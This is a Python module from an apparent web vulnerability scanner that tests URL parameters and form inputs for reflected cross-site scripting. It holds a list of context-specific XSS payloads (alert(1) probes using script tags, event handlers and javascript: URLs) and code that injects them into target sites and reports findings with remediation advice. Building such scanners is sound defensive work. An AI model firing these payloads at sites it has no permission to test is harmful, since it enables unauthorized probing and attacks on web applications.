"""
RedForge — XSS Module
Tests reflected/stored input handling for unsanitized output contexts.
OWASP A03:2021 — Injection
"""

import re
import html
import uuid
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from backend.core.plugin_loader import BaseModule


# Context-aware XSS payloads
XSS_PAYLOADS = {
    "html_context": [
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(1)>',
        '<svg onload=alert(1)>',
        '<body onload=alert(1)>',
        '"><script>alert(1)</script>',
        "';alert(1)//",
    ],
    "attribute_context": [
        '" onfocus="alert(1)" autofocus="',
        "' onfocus='alert(1)' autofocus='",
        '" onmouseover="alert(1)" x="',
        "javascript:alert(1)",
    ],
    "js_context": [
        "';alert(1)//",
        '";alert(1)//',
        "</script><script>alert(1)</script>",
        "'-alert(1)-'",
    ],
    "url_context": [
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
    ],
}

# Simple canary to detect reflection
CANARY_PREFIX = "xssprobe"


class XSSModule(BaseModule):
    MODULE_NAME = "xss"
    MODULE_CATEGORY = "Injection"
    MODULE_DESCRIPTION = "Tests reflected/stored input handling for unsanitized output contexts (HTML, attribute, JS, URL)"
    OWASP_MAPPING = "A03:2021 Injection"
    DEFAULT_SEVERITY = "high"

    async def run(self, target_url: str, config: dict | None = None) -> list[dict]:
        self.status = "running"
        self._log(f"Starting XSS scan against {target_url}")

        parsed = urlparse(target_url)
        params = parse_qs(parsed.query)

        if not params:
            self._log("No URL parameters — testing common parameters and form inputs")
            await self._test_common_params(target_url)
            await self._test_form_inputs(target_url)
        else:
            total = len(params) * (1 + sum(len(v) for v in XSS_PAYLOADS.values()))
            completed = 0

            for param_name in params:
                # Step 1: Reflection detection with canary
                self._log(f"Testing parameter '{param_name}' for input reflection")
                reflection_context = await self._detect_reflection(target_url, parsed, params, param_name)
                completed += 1
                self.update_progress(completed / total)

                if reflection_context:
                    # Step 2: Context-aware payload testing
                    self._log(f"Input reflected in '{reflection_context}' context — testing payloads")
                    payloads = XSS_PAYLOADS.get(f"{reflection_context}_context", [])
                    payloads += XSS_PAYLOADS.get("html_context", [])  # Always try HTML context

                    for payload in payloads:
                        await self._test_payload(target_url, parsed, params, param_name, payload, reflection_context)
                        completed += 1
                        self.update_progress(completed / total)

        self.status = "completed"
        self.update_progress(1.0)
        self._log(f"XSS scan complete — {len(self.findings)} findings")
        return self.findings

    async def _detect_reflection(self, target_url, parsed, params, param_name) -> str | None:
        """Detect if user input is reflected in the response and determine the context."""
        canary = f"{CANARY_PREFIX}{uuid.uuid4().hex[:8]}"

        injected_params = dict(params)
        injected_params[param_name] = [canary]
        test_url = urlunparse(parsed._replace(query=urlencode(injected_params, doseq=True)))

        try:
            response = await self.request_engine.get(test_url)
            body = response.text

            if canary not in body:
                return None  # No reflection

            # Determine reflection context
            context = self._analyze_context(body, canary)
            self._log(f"Parameter '{param_name}' reflected in {context} context")
            return context

        except Exception as e:
            self._log(f"Reflection detection error for {param_name}: {e}")
            return None

    def _analyze_context(self, html_body: str, canary: str) -> str:
        """Determine in which HTML context the canary appears."""
        pos = html_body.find(canary)
        if pos == -1:
            return "html"

        # Get surrounding context (500 chars before and after)
        before = html_body[max(0, pos - 500):pos]
        after = html_body[pos + len(canary):pos + len(canary) + 500]

        # Check if inside a script tag
        if re.search(r'<script[^>]*>[^<]*$', before, re.IGNORECASE):
            return "js"

        # Check if inside an HTML attribute
        if re.search(r'=\s*["\'][^"\']*$', before):
            return "attribute"

        # Check if inside a URL context (href, src, action)
        if re.search(r'(?:href|src|action)\s*=\s*["\'][^"\']*$', before, re.IGNORECASE):
            return "url"

        return "html"

    async def _test_payload(self, target_url, parsed, params, param_name, payload, context):
        """Test a specific XSS payload against a parameter."""
        injected_params = dict(params)
        injected_params[param_name] = [payload]
        test_url = urlunparse(parsed._replace(query=urlencode(injected_params, doseq=True)))

        try:
            response = await self.request_engine.get(test_url)
            body = response.text

            # Check if payload appears unencoded in the response
            if payload in body:
                # Verify it's not HTML-encoded
                encoded_payload = html.escape(payload)
                if encoded_payload not in body or payload != encoded_payload:
                    self.add_finding(
                        title=f"Reflected XSS in '{param_name}' ({context} context)",
                        description=(
                            f"Parameter '{param_name}' is vulnerable to reflected Cross-Site Scripting. "
                            f"The payload was reflected unencoded in a {context} context, "
                            f"allowing arbitrary JavaScript execution in the victim's browser."
                        ),
                        severity="high",
                        evidence={
                            "request": f"GET {test_url}",
                            "payload": payload,
                            "context": context,
                            "parameter": param_name,
                            "response_preview": body[max(0, body.find(payload) - 100):body.find(payload) + len(payload) + 100],
                        },
                        remediation=(
                            "Implement context-aware output encoding: HTML-encode for HTML context, "
                            "JavaScript-encode for JS context, URL-encode for URL context. "
                            "Use a Content Security Policy (CSP) header as a defense-in-depth measure. "
                            "Consider using a templating engine with auto-escaping enabled."
                        ),
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
                    )
                    return  # One finding per param is enough

        except Exception as e:
            self._log(f"XSS payload test error: {e}")

    async def _test_common_params(self, target_url):
        """Test common parameter names for XSS."""
        common_params = ["q", "search", "query", "keyword", "name", "input", "value", "text", "msg", "message"]
        parsed = urlparse(target_url)

        for param in common_params:
            test_url = f"{target_url.rstrip('/')}?{param}=test"
            new_parsed = urlparse(test_url)
            new_params = parse_qs(new_parsed.query)

            context = await self._detect_reflection(test_url, new_parsed, new_params, param)
            if context:
                for payload in XSS_PAYLOADS.get(f"{context}_context", XSS_PAYLOADS["html_context"])[:3]:
                    await self._test_payload(test_url, new_parsed, new_params, param, payload, context)

    async def _test_form_inputs(self, target_url):
        """Find forms and test their input fields for XSS."""
        try:
            response = await self.request_engine.get(target_url)
            body = response.text

            # Find forms with text inputs
            input_pattern = r'<input[^>]*type=["\'](?:text|search|hidden)["\'][^>]*name=["\']([^"\']+)["\']'
            inputs = re.findall(input_pattern, body, re.IGNORECASE)

            parsed = urlparse(target_url)
            for input_name in inputs[:5]:  # Limit to first 5
                test_url = f"{target_url.rstrip('/')}?{input_name}=test"
                new_parsed = urlparse(test_url)
                new_params = parse_qs(new_parsed.query)

                context = await self._detect_reflection(test_url, new_parsed, new_params, input_name)
                if context:
                    for payload in XSS_PAYLOADS["html_context"][:2]:
                        await self._test_payload(test_url, new_parsed, new_params, input_name, payload, context)

        except Exception as e:
            self._log(f"Form input scan error: {e}")
